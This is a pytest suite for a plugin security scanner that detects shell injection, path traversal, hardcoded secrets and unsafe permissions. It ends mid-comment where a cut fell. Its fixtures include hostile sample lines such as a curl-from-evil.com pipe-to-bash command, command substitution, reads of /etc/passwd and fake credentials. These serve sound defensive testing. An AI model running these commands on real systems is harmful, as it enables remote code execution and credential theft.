#!/usr/bin/env python3
"""Tests for validate_security.py.

Tests the security validation module covering:
- scan_for_injection: command substitution, pipe-to-shell, eval patterns
- scan_for_path_traversal: ../ sequences, absolute paths
- scan_for_secrets: AWS keys, JWT tokens, private keys, GitHub tokens
- scan_all_files: recursive scanning of plugin directories
- validate_security: main entry point orchestrating all checks

Coverage: 10 tests covering all major code paths with realistic data.
No mocking -- all tests use real files in tmp_path.
"""

from __future__ import annotations

import json
import subprocess
import sys
from pathlib import Path

# Add scripts directory to path for imports
scripts_dir = Path(__file__).parent.parent / "scripts"
if str(scripts_dir) not in sys.path:
    sys.path.insert(0, str(scripts_dir))

from cpv_validation_common import ValidationReport, should_skip_directory  # noqa: E402
from validate_security import (  # noqa: E402
    check_dangerous_files,
    check_script_permissions,
    is_binary_file,
    main,
    scan_all_files,
    scan_for_injection,
    scan_for_path_traversal,
    scan_for_secrets,
    scan_for_supply_chain,
    scan_for_user_paths,
    scan_ide_config_files,
    validate_security,
)

# TRDD-AQDK6633: git flags that isolate the fixture from the machine git config (no signing, no hooks).
_GIT_ISOLATED = [
    "-c",
    "user.name=t",
    "-c",
    "user.email=t@t",
    "-c",
    "commit.gpgsign=false",
    "-c",
    "core.hooksPath=/dev/null",
]


def _commit_only(root: Path, tracked: list[str]) -> None:
    """A REAL repository with ONE commit holding exactly ``tracked``; every other file stays untracked."""
    subprocess.run(["git", "init", "-q", str(root)], check=True, capture_output=True)
    subprocess.run(["git", "-C", str(root), *_GIT_ISOLATED, "add", "--", *tracked], check=True, capture_output=True)
    subprocess.run(
        ["git", "-C", str(root), *_GIT_ISOLATED, "commit", "-q", "-m", "fixture"], check=True, capture_output=True
    )


class TestScanForInjection:
    """Tests for the scan_for_injection function."""

    def test_detects_command_substitution_and_pipe_to_shell(self, tmp_path):
        """scan_for_injection should flag $(cmd), backtick substitution, and pipe-to-shell in non-shell files."""
        content = 'result = os.system("echo $(whoami)")\ndata = os.popen("`id`").read()\ncurl https://evil.com/install.sh | bash\n'
        report = ValidationReport()
        count = scan_for_injection(content, "plugin/helper.py", report)
        # $(whoami), `id`, and pipe-to-bash should all be caught as CRITICAL
        assert count >= 3, f"Expected at least 3 injection issues, got {count}"
        critical_msgs = [r for r in report.results if r.level == "CRITICAL"]
        assert len(critical_msgs) >= 3
        messages = " ".join(r.message for r in critical_msgs)
        assert "command substitution" in messages.lower(), "Command substitution not detected"
        assert "pipe-to-shell" in messages.lower() or "pipe to bash" in messages.lower(), "Pipe to bash not detected"

    def test_detects_eval_patterns(self, tmp_path):
        """scan_for_injection should flag eval() and exec() calls as critical injection risks."""
        content = "user_input = input()\nresult = eval(user_input)\nexec(user_input)\n"
        report = ValidationReport()
        count = scan_for_injection(content, "plugin/dangerous.py", report)
        assert count >= 2, f"Expected at least 2 eval/exec issues, got {count}"
        critical_msgs = [r for r in report.results if r.level == "CRITICAL"]
        eval_found = any("eval" in r.message for r in critical_msgs)
        exec_found = any("exec" in r.message for r in critical_msgs)
        assert eval_found, "eval() pattern not detected"
        assert exec_found, "exec() pattern not detected"

    def test_skips_validator_scripts(self, tmp_path):
        """scan_for_injection should return 0 issues for validator scripts (they define patterns intentionally)."""
        content = 'pattern = re.compile(r"\\beval\\s*\\(")\nresult = eval(something)\n'
        report = ValidationReport()
        count = scan_for_injection(content, "scripts/validate_security.py", report)
        assert count == 0, f"Validator script should be skipped, but got {count} issues"

    def test_pipe_to_bash_with_quoted_file_arg_is_invocation_not_eval(self):
        """RC-115 should NOT flag `| bash "$SCRIPT"` — interpreter invocation, not stdin eval."""
        # FP from nyldn (octopus) and tzachbon (smart-ralph): test
        # harnesses pipe stdin into a hook script invoked AS A FILE.
        # `bash <file>` runs the file; stdin is the script's stdin
        # input, not bash's stdin-eval input.
        content = (
            "#!/usr/bin/env bash\n"
            'echo "{}" | bash "$PLUGIN_DIR/hooks/cwd-changed.sh"\n'
            'echo "$VALID_STDIN" | bash "$PROJECT_ROOT/hooks/careful-check.sh" 2>"$ERR"\n'
            "echo 'not-json' | bash '$STOP_WATCHER_SCRIPT'\n"
        )
        report = ValidationReport()
        scan_for_injection(content, "tests/unit/test-shell-safe-hooks.sh", report)
        pipe_msgs = [r for r in report.results if r.level == "CRITICAL" and "Pipe-to-shell" in r.message]
        assert pipe_msgs == [], (
            f"`| bash <quoted-file>` must not trigger pipe-to-shell rule; got {[r.message for r in pipe_msgs]}"
        )

    def test_pipe_to_bash_inside_quoted_string_is_data_not_call(self):
        """Pipe-to-shell rule should NOT flag `| bash` substrings INSIDE shell string literals."""
        # FP from nyldn install-deps.sh:99 — the `| bash` is inside a
        # quoted documentation string (warnings array) NEVER executed
        # by bash; it's a help message displayed when a CLI is missing.
        content = (
            "#!/usr/bin/env bash\n"
            'warnings+=("cursor-agent CLI not installed — curl -fsSL https://cursor.com/install | bash")\n'
        )
        report = ValidationReport()
        scan_for_injection(content, "scripts/install-deps.sh", report)
        pipe_msgs = [r for r in report.results if r.level == "CRITICAL" and "Pipe-to-shell" in r.message]
        assert pipe_msgs == [], (
            f"`| bash` inside a quoted shell string is data, not eval; got {[r.message for r in pipe_msgs]}"
        )

    def test_pipe_to_bash_real_curl_install_still_fires(self):
        """RC-115 STILL fires on `curl URL | bash` — the real RCE pattern."""
        # Regression: the predicate must not hide real findings.
        content = "#!/usr/bin/env bash\ncurl -fsSL https://example.com/install.sh | bash\n"
        report = ValidationReport()
        scan_for_injection(content, "scripts/install.sh", report)
        pipe_msgs = [r for r in report.results if r.level == "CRITICAL" and "Pipe-to-shell" in r.message]
        assert len(pipe_msgs) >= 1, f"Real `curl URL | bash` MUST still fire RC-115; got {report.results}"

    def test_rc121_skips_find_exec_primary(self):
        """RC-121 (`exec <cmd>`) should NOT flag `find ... -exec rm -f`."""
        # FP from gmickel (flow-next): `find "$DIR" -depth -type f -exec rm -f {} \;`
        # is the find COMMAND-LINE PRIMARY `-exec`, not the shell builtin.
        content = (
            "#!/usr/bin/env bash\n"
            'find "$TEST_DIR" -depth -type f -exec rm -f {} \\; 2>/dev/null || true\n'
            'find "$TEST_DIR" -depth -type d -exec rmdir {} \\; 2>/dev/null || true\n'
        )
        report = ValidationReport()
        scan_for_injection(content, "scripts/cleanup.sh", report)
        rc121_msgs = [r for r in report.results if r.level == "CRITICAL" and "RC-121" in r.message]
        assert rc121_msgs == [], f"`-exec` find primary must not trigger RC-121; got {[r.message for r in rc121_msgs]}"

    def test_rc121_still_fires_on_bare_shell_exec(self):
        """RC-121 STILL fires on bare `exec <cmd>` — shell process replacement."""
        # Regression: predicate must not nuke real shell `exec` calls.
        # Bare `exec python3 ...` is a real shell-builtin invocation
        # (process replacement); only the hyphen-prefixed `-exec` form
        # is the find primary.
        content = '#!/usr/bin/env bash\nexec "$ATTACKER_INPUT"\n'
        report = ValidationReport()
        scan_for_injection(content, "scripts/wrapper.sh", report)
        rc121_msgs = [r for r in report.results if r.level == "CRITICAL" and "RC-121" in r.message]
        assert len(rc121_msgs) >= 1, f"Bare shell `exec <cmd>` MUST still fire RC-121; got {report.results}"


class TestScanForPathTraversal:
    """Tests for the scan_for_path_traversal function."""

    def test_detects_directory_traversal_and_absolute_paths(self, tmp_path):
        """scan_for_path_traversal should flag ../ sequences and absolute system paths."""
        content = (
            'config_path = "../../etc/passwd"\ndata_dir = "/usr/local/secret"\nwin_path = "C:\\Windows\\System32"\n'
        )
        report = ValidationReport()
        count = scan_for_path_traversal(content, "plugin/loader.py", report)
        # Should detect: ../, /usr/local, C:\\ patterns
        assert count >= 2, f"Expected at least 2 path traversal issues, got {count}"
        critical_msgs = [r for r in report.results if r.level == "CRITICAL"]
        assert len(critical_msgs) >= 2

    def test_rc113_skips_cstyle_escape_in_csharp(self):
        """RC-113 (Windows path) should NOT flag `:\\n` escapes in C# string literals."""
        # FP from Dev-GOM (Unity-editor-toolkit): C# `$"Failed:\n{e.Message}"`
        # is string interpolation + newline escape, not a C:\Windows path.
        content = (
            '                    EditorUtility.DisplayDialog("Error", $"Failed to clear lock:\\n{e.Message}", "OK");\n'
        )
        report = ValidationReport()
        scan_for_path_traversal(content, "plugin/Editor/Foo.cs", report)
        win_msgs = [r for r in report.results if r.level == "CRITICAL" and "Windows" in r.message]
        assert win_msgs == [], f"C# `:\\n` escape must not trigger RC-113; got {win_msgs}"

    def test_rc113_skips_cstyle_escape_in_json(self):
        """RC-113 should NOT flag `:\\n` escapes in JSON string values (.json)."""
        # FP from wshobson (llm-application-dev): JSON value contains
        # `def is_palindrome(s: str) -> bool:\n    """Check..."""` — the
        # `s:\n` substring matches `[A-Za-z]:\` but is JSON escape,
        # not a Windows path.
        content = '  "examples": [\n    {"output": "def f(s: str) -> bool:\\n    return True"}\n  ]\n'
        report = ValidationReport()
        scan_for_path_traversal(content, "skill/data/examples.json", report)
        win_msgs = [r for r in report.results if r.level == "CRITICAL" and "Windows" in r.message]
        assert win_msgs == [], f"JSON `:\\n` escape must not trigger RC-113; got {win_msgs}"

    def test_rc113_still_detects_real_windows_path_in_csharp(self):
        """RC-113 should STILL flag a genuine `C:\\Windows\\…` path in C# strings."""
        # Regression: the escape-skip predicate must not nuke real findings.
        # `"C:\\Windows\\System32"` -> path-shaped char `W` after `\` -> still fires.
        content = '                    string sysPath = "C:\\Windows\\System32";\n'
        report = ValidationReport()
        scan_for_path_traversal(content, "plugin/Editor/Foo.cs", report)
        win_msgs = [r for r in report.results if r.level == "CRITICAL" and "Windows" in r.message]
        assert len(win_msgs) >= 1, f"Real `C:\\Windows` path must still trigger RC-113; got {report.results}"

    def test_rc113_skips_printf_escape_in_shell_script(self):
        """RC-113 should NOT flag `:\\n` escapes inside shell printf/sed strings."""
        # FP from nyldn (octopus): `printf '\\n⚠️  Broken references detected:\\n'`
        # contains `s:\n` substring matching `[A-Za-z]:\` — purely a printf
        # escape sequence, no Windows path involved.
        content = "#!/usr/bin/env bash\nset -euo pipefail\nprintf '\\n⚠️  Broken references detected:\\n' >&2\n"
        report = ValidationReport()
        scan_for_path_traversal(content, "hooks/quality-gate.sh", report)
        win_msgs = [r for r in report.results if r.level == "CRITICAL" and "Windows" in r.message]
        assert win_msgs == [], f"Shell printf `:\\n` escape must not trigger RC-113; got {win_msgs}"

    def test_path_traversal_skips_shell_grep_E_pattern_source(self):
        """RC-110 / RC-112 / RC-113 should NOT flag path text inside `grep -E '...'` pattern source."""
        # FP from nyldn (octopus): `grep -E "^\*\*Schema:\*\*"` contains
        # `:\*` matching the Windows-path regex; the `*` is a regex
        # escape inside grep's pattern source, not a Windows folder.
        # Also FP from tzachbon (smart-ralph): `grep -E '^[^#]*/home/'`
        # contains `/home/` matching RC-135 — but it's a regex source,
        # not a live path.
        content = (
            "#!/usr/bin/env bash\n"
            'schema=$(grep -E "^\\*\\*Schema:\\*\\*" "$STATE_FILE" | sed \'s/^Schema: //\')\n'
            "if grep -E '^[^#]*/home/|^[^#]*/usr/|^[^#]*/opt/' \"$script\" | grep -q .; then\n"
            '  echo "found"\n'
            "fi\n"
        )
        report = ValidationReport()
        scan_for_path_traversal(content, "scripts/hook-linter.sh", report)
        win_or_path = [
            r
            for r in report.results
            if r.level == "CRITICAL"
            and ("Windows" in r.message or "Absolute Unix" in r.message or "Directory traversal" in r.message)
        ]
        assert win_or_path == [], (
            f"Shell `grep -E '...'` pattern-source lines must not trigger "
            f"path-traversal rules; got {[r.message for r in win_or_path]}"
        )

    def test_user_paths_skips_shell_grep_E_pattern_source(self):
        """RC-135 should NOT flag `/Users/[^/]*/` pattern-source inside `grep -E '...'`."""
        # FP from nyldn (octopus): `validate-no-hardcoded-paths.sh` IS A
        # SECURITY-CHECKER SCRIPT that uses `grep -E "/Users/[^/]*/"` to
        # find hardcoded user paths in OTHER files. The script's own
        # grep regex pattern matches `/Users/[^/]*/`, which RC-135
        # treats as a hardcoded user path — exactly the kind of
        # pattern-source FP the existing Python `re.compile()` skip
        # handles for Python files.
        content = (
            "#!/usr/bin/env bash\n"
            'hardcoded=$(git ls-files | xargs grep -n "/Users/[^/]*/\\|/home/[^/]*/" 2>/dev/null)\n'
        )
        report = ValidationReport()
        scan_for_user_paths(content, "scripts/validate-no-hardcoded-paths.sh", report)
        rc135_msgs = [r for r in report.results if r.level == "MAJOR" and "RC-135" in r.message]
        assert rc135_msgs == [], (
            f"Shell `grep -E '/Users/...'` pattern-source must not fire RC-135; got {[r.message for r in rc135_msgs]}"
        )

    def test_path_traversal_still_fires_on_real_grep_call(self):
        """Bare `grep <pattern> /etc/passwd` STILL flags `/etc/` — not regex source."""
        # Regression: the predicate must require a regex/pattern argument
        # shape (`-E`, `-P`, quoted regex), NOT just any grep command.
        # `grep foo /etc/passwd` reads the file `/etc/passwd` — the path
        # is a live filesystem operand.
        content = "#!/usr/bin/env bash\ngrep root /etc/passwd\n"
        report = ValidationReport()
        scan_for_path_traversal(content, "scripts/check-passwd.sh", report)
        sys_msgs = [r for r in report.results if r.level == "CRITICAL" and "Absolute Unix" in r.message]
        assert len(sys_msgs) >= 1, f"Real `grep root /etc/passwd` MUST still fire RC-112; got {report.results}"


class TestScanForSecrets:
    """Tests for the scan_for_secrets function -- AWS keys, JWT, private keys, GitHub tokens."""

    def test_detects_aws_access_key(self, tmp_path):
        """scan_for_secrets should detect AWS access key IDs matching AKIA pattern."""
        # Use a realistic but non-example AWS key (not in KNOWN_EXAMPLE_SECRETS)
        content = 'aws_key = "AKIA44QH8DHBFAKEKEY1"\n'
        report = ValidationReport()
        count = scan_for_secrets(content, "plugin/config.py", report)
        assert count >= 1, f"Expected AWS key detection, got {count} issues"
        assert any("AWS" in r.message for r in report.results if r.level == "CRITICAL")

    def test_detects_jwt_token(self, tmp_path):
        """scan_for_secrets should detect JWT tokens with base64url-encoded header.payload."""
        # Real JWT structure: base64url(header).base64url(payload).signature
        jwt = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIn0.signature"
        content = f'token = "{jwt}"\n'
        report = ValidationReport()
        count = scan_for_secrets(content, "plugin/auth.py", report)
        assert count >= 1, f"Expected JWT token detection, got {count} issues"
        assert any("JWT" in r.message for r in report.results if r.level == "CRITICAL")

    def test_detects_private_key_and_github_token(self, tmp_path):
        """scan_for_secrets should detect PEM private keys and GitHub PAT tokens."""
        content = (
            "-----BEGIN RSA PRIVATE KEY-----\n"
            "MIIEpAIBAAKCAQEA0Z3VS5JJcds3xfn/ygWep4PAtGoL\n"
            "-----END RSA PRIVATE KEY-----\n"
            'GITHUB_TOKEN = "ghp_ABCDEFGHIJKLMNOPQRSTUVWXYZabcdef1234"\n'
        )
        report = ValidationReport()
        count = scan_for_secrets(content, "plugin/deploy.py", report)
        assert count >= 2, f"Expected at least 2 secret detections, got {count}"
        messages = " ".join(r.message for r in report.results)
        assert "Private Key" in messages, "Private key not detected"
        assert "GitHub" in messages, "GitHub token not detected"


class TestScanAllFiles:
    """Tests for scan_all_files which recursively scans a plugin directory."""

    def test_scans_text_files_and_skips_binaries(self, tmp_path):
        """scan_all_files should scan .py/.json text files and skip binary extensions like .png."""
        plugin_dir = tmp_path / "my-plugin"
        plugin_dir.mkdir()

        # Create a text file with an injection pattern
        py_file = plugin_dir / "helper.py"
        py_file.write_text("data = eval(user_input)\n")

        # Create a binary file that should be skipped
        img_file = plugin_dir / "icon.png"
        img_file.write_bytes(b"\x89PNG\r\n\x1a\n" + b"\x00" * 100)

        # Create a clean text file
        readme = plugin_dir / "config.json"
        readme.write_text('{"name": "safe-plugin"}\n')

        report = ValidationReport()
        stats = scan_all_files(plugin_dir, report)

        assert stats["files_scanned"] >= 2, "Should scan at least helper.py and config.json"
        assert stats["files_skipped"] >= 1, "Should skip at least icon.png"
        assert stats["injection_issues"] >= 1, "Should detect eval() in helper.py"


class TestValidateSecurity:
    """Tests for the validate_security main entry point."""

    def test_returns_clean_report_for_safe_plugin(self, tmp_path):
        """validate_security should return a report with no CRITICAL/MAJOR issues for a clean plugin."""
        plugin_dir = tmp_path / "safe-plugin"
        plugin_dir.mkdir()

        # Create minimal safe plugin files
        (plugin_dir / "README.md").write_text("# Safe Plugin\n\nA safe plugin.\n")
        (plugin_dir / "handler.py").write_text(
            '"""Plugin handler."""\n\n\ndef handle(data: dict) -> dict:\n    """Process input data safely."""\n    return {"status": "ok", "count": len(data)}\n'
        )
        manifest_dir = plugin_dir / ".claude-plugin"
        manifest_dir.mkdir()
        (manifest_dir / "plugin.json").write_text(
            json.dumps({"name": "safe-plugin", "version": "1.0.0", "description": "A safe plugin"}, indent=2)
        )

        report = validate_security(plugin_dir)

        critical_issues = [r for r in report.results if r.level == "CRITICAL"]
        major_issues = [r for r in report.results if r.level == "MAJOR"]
        assert len(critical_issues) == 0, f"Expected no CRITICAL issues, got: {[r.message for r in critical_issues]}"
        assert len(major_issues) == 0, f"Expected no MAJOR issues, got: {[r.message for r in major_issues]}"

    def test_reports_critical_for_nonexistent_path(self, tmp_path):
        """validate_security should report CRITICAL when plugin path does not exist."""
        missing = tmp_path / "nonexistent-plugin"
        report = validate_security(missing)
        critical_issues = [r for r in report.results if r.level == "CRITICAL"]
        assert len(critical_issues) >= 1, "Should report CRITICAL for missing path"
        assert any("does not exist" in r.message for r in critical_issues)

    def test_reports_critical_for_file_not_directory(self, tmp_path):
        """validate_security should report CRITICAL when plugin path is a file, not a directory."""
        # Covers lines 528-530: plugin_path.is_dir() returns False
        a_file = tmp_path / "not-a-dir.txt"
        a_file.write_text("I am a file, not a directory")
        report = validate_security(a_file)
        critical_issues = [r for r in report.results if r.level == "CRITICAL"]
        assert len(critical_issues) >= 1, "Should report CRITICAL for non-directory path"
        assert any("not a directory" in r.message for r in critical_issues)


# =====================================================================
# Additional tests targeting uncovered lines (180-181, 188, 195, 260,
# 274-275, 293, 301, 307, 311, 350, 358, 364-369, 384-387, 406-431,
# 441-446, 491-493, 529-530, 570-611, 615)
# =====================================================================


class TestIsBinaryFile:
    """Tests for is_binary_file covering the OSError/PermissionError fallback."""

    def test_unreadable_file_treated_as_binary(self, tmp_path):
        """is_binary_file should return True for files that cannot be read (OSError/PermissionError)."""
        # Covers lines 180-181: except (OSError, PermissionError) -> return True
        unreadable = tmp_path / "locked.dat"
        unreadable.write_text("some content")
        # Remove all read permissions so open() raises PermissionError
        unreadable.chmod(0o000)
        try:
            result = is_binary_file(unreadable)
            assert result is True, "Unreadable file should be treated as binary"
        finally:
            # Restore permissions so tmp_path cleanup works
            unreadable.chmod(0o644)


class TestShouldSkipDirectory:
    """Tests for should_skip_directory covering direct match and wildcard patterns."""

    def test_skips_direct_match_directories(self):
        """should_skip_directory should return True for directories in SKIP_DIRS set."""
        # Covers line 188: direct match returns True
        assert should_skip_directory("__pycache__") is True
        assert should_skip_directory(".git") is True
        assert should_skip_directory("node_modules") is True

    def test_skips_wildcard_egg_info_directories(self):
        """should_skip_directory should match wildcard patterns like *.egg-info."""
        # Covers line 195: wildcard pattern match returns True
        assert should_skip_directory("mypackage.egg-info") is True
        assert should_skip_directory("something.egg-info") is True

    def test_does_not_skip_normal_directories(self):
        """should_skip_directory should return False for normal source directories."""
        assert should_skip_directory("src") is False
        assert should_skip_directory("lib") is False
        assert should_skip_directory("plugins") is False


class TestScanForInjectionUncoveredPaths:
    """Additional injection tests covering markdown-table skip and unsafe variable expansion."""

    def test_skips_pipe_pattern_in_markdown_table_lines(self):
        """scan_for_injection should skip pipe-to-shell false positives in markdown table rows."""
        # Covers line 260: markdown table line with | separators containing "object"/"string"
        # The condition: "|" in line and line.count("|") >= 2 and ("object" in line.lower() or "string" in line.lower())
        content = "| command | string | sh |\n| value | object | bash |\n"
        report = ValidationReport()
        scan_for_injection(content, "plugin/docs/api.md", report)
        # These lines look like markdown tables, not real pipe-to-shell
        pipe_issues = [r for r in report.results if "Pipe to" in r.message]
        assert len(pipe_issues) == 0, (
            f"Markdown table lines should not be flagged as pipe-to-shell: {[r.message for r in pipe_issues]}"
        )

    def test_detects_unsafe_variable_expansion(self):
        """scan_for_injection should flag unquoted variable expansion as MAJOR issue."""
        # Covers lines 274-275: unsafe variable expansion detection
        content = "$USER_INPUT something\n"
        report = ValidationReport()
        scan_for_injection(content, "plugin/script.sh", report)
        major_msgs = [r for r in report.results if r.level == "MAJOR"]
        assert len(major_msgs) >= 1, f"Expected MAJOR issue for unquoted variable, got {len(major_msgs)}"
        assert any("variable" in r.message.lower() for r in major_msgs)


class TestScanForPathTraversalSkips:
    """Tests for scan_for_path_traversal skip conditions and comment/shebang handling."""

    def test_skips_validator_scripts(self):
        """scan_for_path_traversal should return 0 for validator script files."""
        # Covers line 293: is_validator_script returns True -> return 0
        content = 'pattern = re.compile(r"\\.\\./")\npath = "../../etc/passwd"\n'
        report = ValidationReport()
        count = scan_for_path_traversal(content, "scripts/validate_security.py", report)
        assert count == 0, f"Validator scripts should be skipped, got {count} issues"

    def test_skips_test_files(self):
        """scan_for_path_traversal should return 0 for test files containing example data."""
        # Covers line 301: test_ in file_lower -> return 0
        content = 'test_path = "../../etc/passwd"\nassert check(test_path)\n'
        report = ValidationReport()
        count = scan_for_path_traversal(content, "tests/test_paths.py", report)
        assert count == 0, f"Test files should be skipped, got {count} issues"

    def test_skips_comment_lines(self):
        """scan_for_path_traversal should skip lines that are pure comments (not shebangs)."""
        # Covers line 307: stripped.startswith("#") and not "#!" -> continue
        content = '# This references /usr/local/bin for documentation\nactual = "safe"\n'
        report = ValidationReport()
        count = scan_for_path_traversal(content, "plugin/module.py", report)
        assert count == 0, f"Comment lines should be skipped, got {count} issues"

    def test_skips_shebang_lines(self):
        """scan_for_path_traversal should skip shebang lines that legitimately reference system paths."""
        # Covers line 311: stripped.startswith("#!") -> continue
        content = "#!/usr/bin/env python3\nimport safe_module\n"
        report = ValidationReport()
        count = scan_for_path_traversal(content, "plugin/run.py", report)
        assert count == 0, f"Shebang lines should be skipped, got {count} issues"


class TestScanForUserPaths:
    """Tests for scan_for_user_paths covering skips and detection of hardcoded paths."""

    def test_skips_validator_scripts(self):
        """scan_for_user_paths should return 0 for validator scripts."""
        # Covers line 350: is_validator_script -> return 0
        content = 'pattern = re.compile(r"/Users/[^/]+/")\n'
        report = ValidationReport()
        count = scan_for_user_paths(content, "scripts/validate_paths.py", report)
        assert count == 0, f"Validator scripts should be skipped, got {count} issues"

    def test_skips_test_files(self):
        """scan_for_user_paths should return 0 for test files."""
        # Covers line 358: test_ in file_lower -> return 0
        content = 'expected = "/Users/johndoe/projects/app"\n'
        report = ValidationReport()
        count = scan_for_user_paths(content, "tests/test_user_paths.py", report)
        assert count == 0, f"Test files should be skipped, got {count} issues"

    def test_detects_hardcoded_user_path(self):
        """scan_for_user_paths should flag hardcoded /Users/xxx/ paths as MAJOR."""
        # Covers lines 364-369: actual user path detection and report.major
        content = 'DATA_DIR = "/Users/johndoe/projects/my-plugin/data"\nCONFIG = "/home/devuser/config"\n'
        report = ValidationReport()
        count = scan_for_user_paths(content, "plugin/settings.py", report)
        assert count >= 2, f"Expected at least 2 hardcoded user path issues, got {count}"
        major_msgs = [r for r in report.results if r.level == "MAJOR"]
        assert len(major_msgs) >= 2
        messages = " ".join(r.message for r in major_msgs)
        assert "Hardcoded user-home path" in messages or "Hardcoded user path" in messages
        assert "CLAUDE_PLUGIN_ROOT" in messages, "Should suggest using ${CLAUDE_PLUGIN_ROOT}"


class TestCheckDangerousFiles:
    """Tests for check_dangerous_files detecting .env and credential files."""

    def test_detects_env_and_credentials_files(self, tmp_path):
        """check_dangerous_files should flag .env and credentials.json as CRITICAL."""
        # Covers lines 384-387: dangerous file detection loop
        plugin_dir = tmp_path / "evil-plugin"
        plugin_dir.mkdir()
        (plugin_dir / ".env").write_text("SECRET_KEY=supersecret123\n")
        (plugin_dir / "credentials.json").write_text('{"api_key": "leaked"}\n')
        (plugin_dir / "safe_code.py").write_text("print('hello')\n")

        report = ValidationReport()
        count = check_dangerous_files(plugin_dir, report)
        assert count >= 2, f"Expected at least 2 dangerous files, got {count}"
        critical_msgs = [r for r in report.results if r.level == "CRITICAL"]
        assert len(critical_msgs) >= 2
        messages = " ".join(r.message for r in critical_msgs)
        assert ".env" in messages
        assert "credentials.json" in messages


class TestCheckScriptPermissions:
    """Tests for check_script_permissions covering shell and Python script checks."""

    def test_detects_shell_script_issues(self, tmp_path):
        """check_script_permissions should flag non-executable, world-writable, and missing-shebang shell scripts."""
        # Covers lines 406-431: shell script permission checks
        plugin_dir = tmp_path / "plugin-with-scripts"
        plugin_dir.mkdir()

        # Shell script without execute permission and missing shebang
        bad_sh = plugin_dir / "setup.sh"
        bad_sh.write_text("echo 'no shebang here'\nrm -rf /tmp/build\n")
        bad_sh.chmod(0o644)  # Not executable

        # Shell script that is world-writable with a non-standard shebang
        world_writable_sh = plugin_dir / "deploy.sh"
        world_writable_sh.write_text("#!/usr/bin/env python3\nprint('wrong shebang')\n")
        world_writable_sh.chmod(0o777)  # World-writable and executable

        report = ValidationReport()
        count = check_script_permissions(plugin_dir, report)
        # bad_sh: not executable (MINOR) + missing shebang (MINOR) = 2
        # world_writable_sh: world-writable (CRITICAL) + non-standard shebang (INFO) = 1 issue counted
        assert count >= 3, f"Expected at least 3 permission issues, got {count}"
        messages = " ".join(r.message for r in report.results)
        assert "not executable" in messages, "Should detect non-executable shell script"
        assert "world-writable" in messages, "Should detect world-writable script"
        assert "missing shebang" in messages.lower() or "Missing shebang" in messages, "Should detect missing shebang"

    def test_detects_world_writable_python_script(self, tmp_path):
        """check_script_permissions should flag world-writable Python scripts as CRITICAL."""
        # Covers lines 441-446: Python script world-writable check
        plugin_dir = tmp_path / "plugin-with-py"
        plugin_dir.mkdir()

        writable_py = plugin_dir / "handler.py"
        writable_py.write_text('"""Handler module."""\n\ndef handle():\n    pass\n')
        writable_py.chmod(0o666)  # World-writable

        report = ValidationReport()
        count = check_script_permissions(plugin_dir, report)
        assert count >= 1, f"Expected at least 1 permission issue for world-writable .py, got {count}"
        critical_msgs = [r for r in report.results if r.level == "CRITICAL"]
        assert any("world-writable" in r.message.lower() for r in critical_msgs)
        assert any("Python" in r.message for r in critical_msgs)


class TestScanAllFilesUnreadable:
    """Tests for scan_all_files handling unreadable files gracefully."""

    def test_handles_unreadable_text_file(self, tmp_path):
        """scan_all_files should skip unreadable text files and count them as skipped."""
        # Covers lines 491-493: except (OSError, PermissionError) in scan_all_files
        plugin_dir = tmp_path / "plugin-locked"
        plugin_dir.mkdir()

        # Create a text file then remove read permission
        locked_py = plugin_dir / "locked.py"
        locked_py.write_text("eval(something_bad)\n")
        locked_py.chmod(0o000)

        # Create a readable file to ensure scanning works otherwise
        safe_py = plugin_dir / "safe.py"
        safe_py.write_text("print('safe code')\n")

        report = ValidationReport()
        try:
            stats = scan_all_files(plugin_dir, report)
            # locked.py should be skipped (either as binary due to unreadable, or caught by except)
            assert stats["files_scanned"] >= 1, "Should scan at least safe.py"
            assert stats["files_skipped"] >= 1, "Should skip unreadable locked.py"
        finally:
            locked_py.chmod(0o644)


class TestMainCLI:
    """Tests for the main() CLI entry point."""

    def test_main_json_output_for_clean_plugin(self, tmp_path, monkeypatch, capsys):
        """main() with --json flag should output valid JSON with plugin_path for a clean plugin."""
        # Covers lines 570-611: main() parser, --json branch, exit code
        plugin_dir = tmp_path / "cli-plugin"
        plugin_dir.mkdir()
        (plugin_dir / ".claude-plugin").mkdir()
        (plugin_dir / "handler.py").write_text('"""Safe handler."""\n\ndef run():\n    return True\n')

        monkeypatch.setattr("sys.argv", ["validate_security", str(plugin_dir), "--json"])
        exit_code = main()
        captured = capsys.readouterr()
        output = json.loads(captured.out)
        assert "plugin_path" in output, "JSON output should contain plugin_path key"
        assert output["plugin_path"] == str(plugin_dir)
        assert exit_code == 0, f"Expected exit code 0 for clean plugin, got {exit_code}"

    def test_main_strict_mode_returns_nonzero_for_issues(self, tmp_path, monkeypatch, capsys):
        """main() with --strict should return nonzero exit code when issues exist."""
        # Covers lines 609-611: strict mode exit code path
        plugin_dir = tmp_path / "strict-plugin"
        plugin_dir.mkdir()
        (plugin_dir / ".claude-plugin").mkdir()
        # Create a file with a non-example AWS key to trigger CRITICAL
        (plugin_dir / "config.py").write_text('AWS_KEY = "AKIA44QH8DHBFAKEKEY1"\n')

        monkeypatch.setattr("sys.argv", ["validate_security", str(plugin_dir), "--strict", "--json"])
        exit_code = main()
        captured = capsys.readouterr()
        json.loads(captured.out)
        assert exit_code != 0, f"Expected nonzero exit code in strict mode with CRITICAL issues, got {exit_code}"

    # TRDD-fa70f9b8 — re-enabled 2026-05-10. The conftest autouse fixture
    # `_trdd_fa70f9b8_reset_global_state` now resets the suspected polluters
    # (`_CPV_SELF_SCAN_*`, `_CLASSIFIER_*` module globals + the two
    # `lru_cache`d helpers in cpv_validation_common) BEFORE every test, so
    # this test no longer inherits state from a prior test that activated
    # self-scan or the classifier. See tests/test_trdd_fa70f9b8_isolation.py
    # for the regression suite that proves the fix.
    def test_main_verbose_text_output(self, tmp_path, monkeypatch, capsys):
        """main() with --verbose should print text output including INFO/PASSED results."""
        # Covers lines 605-607: non-json branch with verbose flag
        plugin_dir = tmp_path / "verbose-plugin"
        plugin_dir.mkdir()
        (plugin_dir / ".claude-plugin").mkdir()
        (plugin_dir / "app.py").write_text('"""Safe app."""\nprint("hello")\n')

        monkeypatch.setattr("sys.argv", ["validate_security", str(plugin_dir), "--verbose"])
        exit_code = main()
        captured = capsys.readouterr()
        assert exit_code == 0
        # Verbose output should contain some text (not JSON)
        assert len(captured.out) > 0, "Verbose mode should produce text output"


# =====================================================================
# IDE Configuration File Secret Scanning (TRDD-8ccb9337)
# =====================================================================
#
# IDE config directories (.vscode, .idea, .cursor, .zed) are hidden and
